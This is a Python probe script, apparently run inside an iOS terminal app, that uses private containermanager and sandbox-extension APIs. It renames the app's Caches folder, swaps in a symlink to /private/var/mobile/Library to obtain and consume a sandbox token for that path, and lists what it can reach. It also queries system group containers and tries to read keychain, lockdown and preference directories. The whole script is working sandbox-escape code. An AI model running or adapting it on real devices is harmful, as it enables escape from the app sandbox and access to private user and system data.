#!/usr/bin/env python3
"""mg_probe.py v3.8 — rename WITH token active + SystemGroup set_identifiers"""
import ctypes, errno, os, sys
try:
    import plistlib
except ImportError:
    plistlib = None

LIB = "/private/var/mobile/Library"

cm   = ctypes.CDLL('/usr/lib/system/libsystem_containermanager.dylib')
xpc  = ctypes.CDLL('/usr/lib/system/libxpc.dylib')
libc = ctypes.CDLL('libSystem.dylib')

libc.sandbox_extension_consume.restype  = ctypes.c_int64
libc.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
libc.sandbox_extension_release.restype  = ctypes.c_int
libc.sandbox_extension_release.argtypes = [ctypes.c_int64]
libc.free.argtypes                      = [ctypes.c_void_p]

xpc.xpc_array_create.restype        = ctypes.c_void_p
xpc.xpc_array_create.argtypes       = [ctypes.c_void_p, ctypes.c_size_t]
xpc.xpc_string_create.restype       = ctypes.c_void_p
xpc.xpc_string_create.argtypes      = [ctypes.c_char_p]
xpc.xpc_array_append_value.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
xpc.xpc_release.argtypes            = [ctypes.c_void_p]

cm.container_query_create.restype                 = ctypes.c_void_p
cm.container_query_create.argtypes                = []
cm.container_query_set_class.argtypes             = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.argtypes    = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.argtypes   = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_get_single_result.restype      = ctypes.c_void_p
cm.container_query_get_single_result.argtypes     = [ctypes.c_void_p]
cm.container_query_free.argtypes                  = [ctypes.c_void_p]
cm.container_object_get_path.restype              = ctypes.c_char_p
cm.container_object_get_path.argtypes             = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype           = ctypes.c_void_p
cm.container_copy_sandbox_token.argtypes          = [ctypes.c_void_p]
cm.container_object_free.argtypes                 = [ctypes.c_void_p]

HAS_SET_IDS = hasattr(cm, 'container_query_set_identifiers')
if HAS_SET_IDS:
    cm.container_query_set_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]


def q2(klass, ids=None, part=None, flags=None, use_ids=False):
    qq = cm.container_query_create()
    if not qq:
        return None, None, "qq=NULL"
    cm.container_query_set_class(qq, klass)
    if ids is not None:
        arr = xpc.xpc_array_create(None, 0)
        for g in ids:
            sv = xpc.xpc_string_create(g.encode())
            xpc.xpc_array_append_value(arr, sv)
            xpc.xpc_release(sv)
        if use_ids and HAS_SET_IDS:
            cm.container_query_set_identifiers(qq, arr)
        else:
            cm.container_query_set_group_identifiers(qq, arr)
        xpc.xpc_release(arr)
    if part is not None:
        cm.container_query_operation_set_part(qq, part)
    if flags is not None:
        cm.container_query_operation_set_flags(qq, flags)
    obj = cm.container_query_get_single_result(qq)
    if not obj:
        cm.container_query_free(qq)
        return None, None, "NULL"
    p = cm.container_object_get_path(obj)
    t = cm.container_copy_sandbox_token(obj)
    if p is None:
        path = None
    elif isinstance(p, bytes):
        path = p.decode(errors="replace")
    else:
        path = ctypes.string_at(p).decode(errors="replace")
    tok = None
    if t:
        try:
            tok = ctypes.string_at(t).decode(errors="replace")
        finally:
            libc.free(t)
    cm.container_object_free(obj)
    cm.container_query_free(qq)
    return path, tok, None


def section(name):
    print("\n" + "=" * 55, flush=True)
    print(name, flush=True)
    print("=" * 55, flush=True)


def detect_bundle_id():
    if plistlib is None:
        return None
    exe = sys.executable
    cands = []
    if exe and ".app/" in exe:
        cands.append(exe[:exe.index(".app/") + 5] + "/Info.plist")
    cands.append("/private/var/containers/Bundle/Application/62FC8EC8-08DD-4D88-9BC4-470BB5E57924/LibTerm.app/Info.plist")
    for p in cands:
        if os.path.exists(p):
            try:
                with open(p, "rb") as f:
                    pl = plistlib.loads(f.read())
                bid = pl.get("CFBundleIdentifier")
                if bid:
                    return bid
            except Exception:
                pass
    return None


def get_root():
    cwd = os.getcwd()
    for suffix in ["/Documents", "/Library", "/tmp"]:
        if cwd.endswith(suffix):
            return os.path.dirname(cwd)
    return cwd


print("=" * 60, flush=True)
print("v3.8 — rename WITH token active + SystemGroup set_identifiers", flush=True)
print("=" * 60, flush=True)

bid = detect_bundle_id()
print("bundle_id: %r" % bid, flush=True)
if not bid:
    sys.exit(1)

root = get_root()
print("root: %s" % root, flush=True)


section("A. Acquire APP_DATA token")
app_tok = None
for flags in [0x900000001, 0x900000000]:
    p, t, e = q2(2, [bid], part=0, flags=flags, use_ids=True)
    tl = len(t) if t else 0
    print("  flags=%s tok=%d path=%s" % (hex(flags), tl, p), flush=True)
    if tl > 0 and app_tok is None:
        app_tok = t
        print("    ^ saved", flush=True)


section("B. Rename Library/Caches WITH APP_DATA token active")
caches = os.path.join(root, "Library", "Caches")
bak = caches + ".probe_bak"

# Clean state
if os.path.islink(caches):
    os.unlink(caches)
if os.path.lexists(bak):
    try:
        if os.path.isdir(bak) and not os.path.islink(bak):
            import shutil
            shutil.rmtree(bak)
        else:
            os.unlink(bak)
    except OSError:
        pass

h = -1
if app_tok:
    h = libc.sandbox_extension_consume(app_tok.encode())
    print("  consume -> handle=%d" % h, flush=True)

print("  caches exists=%s dir=%s" % (os.path.exists(caches), os.path.isdir(caches)), flush=True)
try:
    os.rename(caches, bak)
    print("  ★★★ RENAME OK WITH TOKEN!", flush=True)
    # Try symlink + query immediately
    try:
        os.symlink(LIB, caches)
        print("  symlink installed", flush=True)
        for part in [3, 0, 2]:
            for flags in [0x8100000000, 0x900000001, 0x900000000]:
                p, t, e = q2(2, [bid], part=part, flags=flags, use_ids=True)
                tl = len(t) if t else 0
                tp = [x for x in (t or "").split(";") if x.startswith("/")]
                match = any(LIB in x for x in tp)
                print("  part=%d flags=%s tok=%d path=%s%s" % (
                    part, hex(flags), tl, p or "", " ★MATCH" if match else ""), flush=True)
                if match:
                    print("  ★★★ TOKEN FOR mobile/Library: %s" % t[:200], flush=True)
                    h2 = libc.sandbox_extension_consume(t.encode())
                    if h2 >= 0:
                        print("  consumed h2=%d" % h2, flush=True)
                        try:
                            entries = os.listdir(LIB)
                            print("  ★★★ mobile/Library LISTDIR: %d entries" % len(entries), flush=True)
                            for e2 in entries[:10]:
                                print("      - %s" % e2, flush=True)
                        except OSError as e2:
                            print("  listdir err: %d" % e2.errno, flush=True)
                        libc.sandbox_extension_release(h2)
    finally:
        try:
            if os.path.islink(caches):
                os.unlink(caches)
            if os.path.lexists(bak):
                os.rename(bak, caches)
            print("  restored", flush=True)
        except OSError as e:
            print("  restore err: %s" % e, flush=True)
except OSError as e:
    print("  RENAME FAIL errno=%d (%s)" % (e.errno, errno.errorcode.get(e.errno, "?")), flush=True)

if h >= 0:
    libc.sandbox_extension_release(h)
    print("  released %d" % h, flush=True)


section("C. Rename fresh dir in Library (test if rename works at all)")
testdir = os.path.join(root, "Library", ".probe_testdir")
testbak = testdir + ".probe_bak"
for p in [testdir, testbak]:
    if os.path.isdir(p) and not os.path.islink(p):
        try:
            import shutil
            shutil.rmtree(p)
        except OSError:
            pass
    elif os.path.lexists(p):
        try:
            os.unlink(p)
        except OSError:
            pass

try:
    os.mkdir(testdir, 0o700)
    print("  created %s" % testdir, flush=True)
    try:
        os.rename(testdir, testbak)
        print("  ★ rename OK (fresh dir in Library is writable)", flush=True)
        os.rename(testbak, testdir)
    except OSError as e:
        print("  rename FAIL errno=%d (%s)" % (e.errno, errno.errorcode.get(e.errno, "?")), flush=True)
except OSError as e:
    print("  mkdir FAIL errno=%d (%s) — Library not writable" % (e.errno, errno.errorcode.get(e.errno, "?")), flush=True)

# Cleanup
for p in [testdir, testbak]:
    try:
        if os.path.isdir(p) and not os.path.islink(p):
            import shutil
            shutil.rmtree(p)
        elif os.path.lexists(p):
            os.unlink(p)
    except OSError:
        pass


section("D. File-level write test in Library")
testfile = os.path.join(root, "Library", ".probe_testfile")
try:
    with open(testfile, "wb") as f:
        f.write(b"x")
    print("  CREATE OK: %s" % testfile, flush=True)
    os.unlink(testfile)
except OSError as e:
    print("  CREATE FAIL errno=%d (%s)" % (e.errno, errno.errorcode.get(e.errno, "?")), flush=True)


section("E. set_identifiers with SystemGroup identifiers")
if HAS_SET_IDS:
    for sg in ["systemgroup.com.apple.mobilegestaltcache",
               "systemgroup.com.apple.configurationprofiles"]:
        for klass in [8, 10, 2]:
            for part in [0, 2, 3]:
                for flags in [0x900000001, 0x900000000]:
                    p, t, e = q2(klass, [sg], part=part, flags=flags, use_ids=True)
                    if p or (t and len(t) > 0):
                        print("  %s class=%d part=%d flags=%s tok=%d path=%s" % (
                            sg, klass, part, hex(flags), len(t) if t else 0, p), flush=True)
    print("  (empty output = no results)", flush=True)
else:
    print("  set_identifiers not available", flush=True)


section("F. Other potentially readable paths")
paths = [
    ("/private/var/installd/Library/MobileInstallation", "MobileInstallation"),
    ("/private/var/preferences", "preferences"),
    ("/private/var/keychains", "keychains"),
    ("/private/var/db/lockdown", "lockdown"),
    ("/private/var/mobile/Media", "Media"),
    ("/private/var/containers/Bundle/Application", "Bundle/Application"),
    ("/private/var/containers/Shared/AppGroup", "Shared/AppGroup"),
]
for p, lbl in paths:
    try:
        st = os.stat(p)
        info = "OK size=%d dir=%s" % (st.st_size, os.path.isdir(p))
        if os.path.isdir(p):
            try:
                entries = os.listdir(p)
                info += " entries=%d %s" % (len(entries), entries[:3])
            except OSError as e:
                info += " listdir_err=%d" % e.errno
        print("  %-25s %s" % (lbl, info), flush=True)
    except OSError as e:
        print("  %-25s STAT ERR errno=%d (%s)" % (lbl, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)


section("G. Cleanup check")
for p, lbl in [(caches, "Library/Caches"), (caches + ".probe_bak", "Caches.bak"),
               (testdir, "testdir"), (testbak, "testbak")]:
    exists = os.path.lexists(p)
    print("  %-15s exists=%s%s" % (lbl, exists,
          (" symlink->" + os.readlink(p)) if os.path.islink(p) else ""), flush=True)

print("\n=== DONE ===", flush=True)